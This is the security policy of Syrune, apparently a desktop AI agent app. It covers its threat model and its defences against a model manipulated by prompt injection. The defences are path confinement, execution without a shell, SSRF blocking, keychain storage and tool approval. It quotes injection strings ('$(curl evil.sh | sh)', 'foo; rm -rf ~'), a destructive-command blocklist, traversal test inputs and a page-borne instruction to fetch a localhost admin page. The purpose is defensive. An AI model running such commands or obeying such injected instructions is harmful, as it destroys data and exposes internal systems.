# Security

Syrune can read files, write files, and run programs on your machine. That makes
it a security-relevant program, and it should say clearly what it does and does
not defend against.

## Reporting a vulnerability

Open a [private security advisory](https://docs.github.com/en/code-security/security-advisories/guidance-on-reporting-and-writing-information-about-vulnerabilities/privately-reporting-a-security-vulnerability)
on this repository, or email `syruneai@outlook.com`.

Please include what you did, what happened, and what you expected. A proof of
concept is welcome but not required. We will acknowledge within a few days.

**Do not open a public issue for anything exploitable.**

## The threat model

The thing being defended against is **a model that has been talked into doing
something harmful** — by a prompt injection in a file it reads, by a web page it
fetches, or simply by being wrong. The user is trusted; the model is not.

It is *not* a sandbox against a hostile local user. Anyone who can run code as
your user can already read your files. Syrune does not try to stop that.

## What is enforced, and where

All of it lives in Rust. The frontend sends intents over IPC and cannot bypass
these — it has no filesystem or process access of its own.

### 1. Paths are confined to one folder

`tools::resolve_in_root` (`src-tauri/src/tools/mod.rs`) is the only way a
tool reaches a path.

- The project root is canonicalised once, at the moment the user chooses it.
- Absolute paths are rejected outright.
- Any `..` component is rejected outright, before touching the filesystem.
- The resolved path must still start with the canonical root afterwards.

The canonicalisation step is what makes symlinks honest: a symlink pointing
outside the root resolves to its target, and the prefix check then fails. String
comparison without canonicalising is the bug that lets `./../..` through.

Files that do not exist yet (a write) are handled by canonicalising the deepest
*existing* ancestor and re-attaching the remainder, so creating a new file is
still checked.

### 2. Commands do not go through a shell

`tools::shell::run` takes a program and an argument vector and executes it
directly — never `sh -c`, never `cmd /c`.

This removes the entire class of injection where a model writes
`foo; rm -rf ~` or `$(curl evil.sh | sh)` and an interpreter obliges. Those
characters arrive as literal argument bytes.

The cost is real: pipes, globs and redirection do not work. That is a deliberate
trade, and the tool tells the model so.

A blocklist additionally refuses `rm`, `rmdir`, `dd`, `mkfs`, `diskutil`,
`shutdown` and similar, matched on the file stem so `./rm` and `/bin/rm` are
both caught. This is not a security boundary — the OS permissions of the app
are. It exists to stop the common case of a model tidying up a working
directory.

### 3. Web fetch cannot reach this machine

`tools/web.rs` resolves the host first and refuses loopback, RFC1918, CGNAT,
link-local, unique-local IPv6 and the cloud-metadata endpoint
`169.254.169.254`. The address it checked is the address it connects to, so a
hostname that resolves differently on the second lookup cannot slip past.
Redirects are followed one hop at a time and every hop is checked again —
a redirect to `http://127.0.0.1:...` is the obvious attempt. Bodies are
streamed against a size cap and only textual content types are accepted.

The threat is concrete: a page can contain an instruction to fetch
`http://localhost:8080/admin` and paste the result into the reply. Refusing the
request is the cheap way to make that instruction useless.

### 4. API keys live in the OS keychain

`secrets.rs` uses the platform store: Keychain on macOS, Credential Manager on
Windows, Secret Service on Linux. Keys are never written to a config file, and
the frontend never receives one — settings show a masked form only.

If the keychain is unavailable, the call fails. There is no silent fallback to a
plain file, because a silent fallback is worse than a visible failure.

### 5. The webview is locked down

- `contextIsolation` on, `nodeIntegration` off.
- A Content-Security-Policy that permits no remote script and no remote frame.
- No remote content is ever loaded into the app window.

### 6. Tool calls are approved

Every call is shown with its arguments before it runs. "Always allow" is
per-recorded per tool and revocable.

## What is *not* defended against

Being explicit about this matters more than the list above.

- **A user who clicks Allow on something harmful.** The approval dialog is the
  last line of defence and it depends on a person reading it.
- **Data the model reads being fed back to a cloud provider.** If you use
  OpenAI, Claude, Gemini or OpenRouter, your conversation goes to them. Use the
  local Mote model, or no provider, if that is not acceptable. The app does not
  proxy or filter this.
- **Prompt injection.** A malicious file or web page can still persuade the
  model to *propose* a harmful action. The confinement limits what the action
  can reach; it does not stop the proposal.
- **Resource exhaustion.** A command is killed after its timeout and its output
  is capped, but a build can still use all your CPU and disk while it runs.
- **Anything outside the chosen folder** is unreachable by the tools, but the
  app itself is a normal user-level process.

## Tests

The rules above are asserted, not just documented. `cargo test` covers:

| Test | Asserts |
|---|---|
| `refuses_parent_directory_escapes` | `../etc/passwd`, `a/../../b`, `/etc/passwd` all fail |
| `blocks_destructive_programs` | `rm`, `/bin/rm` refused |
| `runs_without_a_shell` | `hello; whoami` arrives as one literal argument |
| `rejects_path_traversal_in_ids` | a crafted conversation id cannot escape its folder |
| `delete_refuses_a_traversing_id` | same, on the delete path |
| `no_optional_whitespace_after_the_open_tag` | the tool grammar has no stall point |

If you change anything in `tools/`, run `cargo test` before opening a pull
request. A pull request that weakens one of these tests needs to explain why.
